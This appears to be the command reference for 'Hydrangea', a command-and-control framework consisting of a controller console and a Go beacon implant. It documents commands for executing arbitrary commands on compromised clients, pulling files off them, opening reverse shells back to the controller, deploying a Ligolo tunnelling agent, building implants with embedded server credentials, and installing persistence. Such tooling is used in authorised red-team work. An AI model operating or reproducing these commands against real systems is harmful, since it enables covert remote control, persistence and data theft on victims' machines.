# Hydrangea Controller REPL – Command Reference

---

## use

Set the active client context for subsequent commands.
If no `--client` is provided on other commands, this one will be used.

**Arguments**

* `client` – Client ID to activate.

**Examples**

```bash
>> use laptop1
>> list --path /var/log
```

---

## unuse

Clear the active client.
If a client ID is given, it only clears if it matches the current one.

**Arguments**

* `client` (optional) – ID to unuse.

**Examples**

```bash
>> unuse
>> unuse laptop1
```

---

## clients

List all currently connected clients.

**Examples**

```bash
>> clients
```

---

## ping

Send a ping to a client.

**Arguments**

* `--client <id>` (optional) – Target client. Uses context if omitted.

**Examples**

```bash
>> ping --client laptop1
>> use laptop1
>> ping
```

---

## list

List a directory on the client.

**Arguments**

* `--client <id>` (optional)
* `--path <p>` (default: `.`)
* `--wait` – Wait for result and display
* `--timeout <sec>` – When using `--wait` (default: 10)

**Examples**

```bash
>> list --client laptop1 --path /etc
>> list --wait --path /var/log
```

---

## pull

Pull a file from the client to the server.

**Arguments**

* `--client <id>` (optional)
* `--src <path>` – File on the client
* `--dest <path>` – Save path on the server

**Examples**

```bash
>> pull --client laptop1 --src /etc/hosts --dest ./hosts.copy
```

---

## push

Push a local file from the controller to a client.

**Arguments**

* `--client <id>` (optional)
* `--src <path>` – Local file on controller
* `--dest <path>` – Destination path on client

**Examples**

```bash
>> push --client laptop1 --src ./script.sh --dest /tmp/script.sh
```

---

## exec

Execute a system command on the client.

**Arguments**

* `--client <id>` (optional)
* `--command <cmd>` – String or JSON list
* `--shell` – Run via shell
* `--cwd <dir>` – Working directory
* `--timeout <sec>` – Default: 30

**Examples**

```bash
>> exec --client laptop1 --command "uname -a" --shell
>> exec --command '["ls","-la"]'
```

---

## session

Fetch system/session information from a client.

**Arguments**

* `--client <id>` (optional)
* `--timeout <sec>` (default: 1)

**Examples**

```bash
>> session --client laptop1
>> session
```

---

## build-client

Compile Go clients with server details embedded.

**Arguments**

* `--server-host <host>`
* `--server-port <port>`
* `--build-auth-token <token>`
* `--client-id <id>`
* `--out <dir>` – Default: `./dist`
* `--os <linux|windows>` (repeatable)
* `--arch <amd64|arm64>` – Default: amd64

**Examples**

```bash
>> build-client --server-host 10.0.0.1 --server-port 9000 \
   --build-auth-token secret --os linux --os windows
```

---

## server-status

Check the server’s health.

**Examples**

```bash
>> server-status
```

---

## reverse-shell

Start a reverse shell from a client back to the controller.

**Arguments**

* `controller_addr <host:port>`
* `--client <id>` (optional)

**Examples**

```bash
>> reverse-shell 127.0.0.1:4444 --client laptop1
```

---

## port-forward

Upload and run a Ligolo agent for port forwarding.

**Arguments**

* `--ligolo-path <path>` – Path to Ligolo binary
* `--connect-args "<args>"` – Passed to `--connect`
* `--client <id>` (optional)

**Examples**

```bash
>> port-forward --ligolo-path ./ligolo --connect-args "127.0.0.1:1000 -slefcert" --client laptop1
```

---

## local

Run a local shell command on the controller machine.

**Arguments**

* `local_command` – The command to run

**Examples**

```bash
>> local ls -la
```

---

## help

Show help for all commands or a specific one.

**Examples**

```bash
>> help
>> help exec
```

---

## quit / exit

Exit the REPL console.

**Examples**

```bash
>> quit
>> exit
```

# Hydrangea Beacon – Command Reference

```
./hydrangea-client-linux-amd64 -h
Usage of ./hydrangea-client-linux-amd64:
  -auth-token string
        Auth token (default "secret")
  -client-id string
        Client ID (default: hostname) (default "default")
  -debug
        Print debug info and exit
  -persist
        Schedule persistence on the system (requires appropriate permissions)
  -port int
        Server port (default 9000)
  -root string
        Base directory for relative paths (default ".")
  -server string
        Server IP/host (default "127.0.0.1")
  -test-connection
        Test connection to server and exit
```

---

## connect

Default function of Hydrangea beacon. Attempts to connect to the server with the provided information given during beacon build. Those parameters can be partially or completly overwritten with flags.

**Examples**

```bash
# connection loop with build parameters
$ ./hydrangea-beacon 

# connection loop with partially overwritten parameters
$ ./hydrangea-beacon -auth-token NewAuthToken123 -port 8888
```

---

## debug

Print the current connection configuration of the beacon.

**Examples**

```bash
$ ./hydrangea-beacon -debug
Server: 127.0.0.1
Port: 9000
Auth Token: secret
Client ID: default
Root: .
```

---

## test-connection

Attempts to connect to the server but disconnect directly after. This is only to see if server is reachable. Works just like the normal connection behavior.

**Examples**

```bash
# Test connection with build parameters
$ ./hydrangea-beacon -test-connection

# Test connection with partially overwritten parameters
$ ./hydrangea-beacon -auth-token NewAuthToken123 -port 8888 -test-connection
```
---

## persist

Installs system persistence on the current device. The parameters given to the persistence system can also be overwritten.

**Examples**

```bash
# Persist with build parameters
$ ./hydrangea-beacon -persist

# Persist with partially overwritten parameters
$ ./hydrangea-beacon -auth-token NewAuthToken123 -port 8888 -persist
```
---

## device-info

Gathers for you the important information you might need on the beaconed device. Most of them can be gather from the CTL with command `session` and `exec`, but this one speeds up the process.

**Examples**

```bash
# Gather information
$ ./hydrangea-beacon -device-info
```
---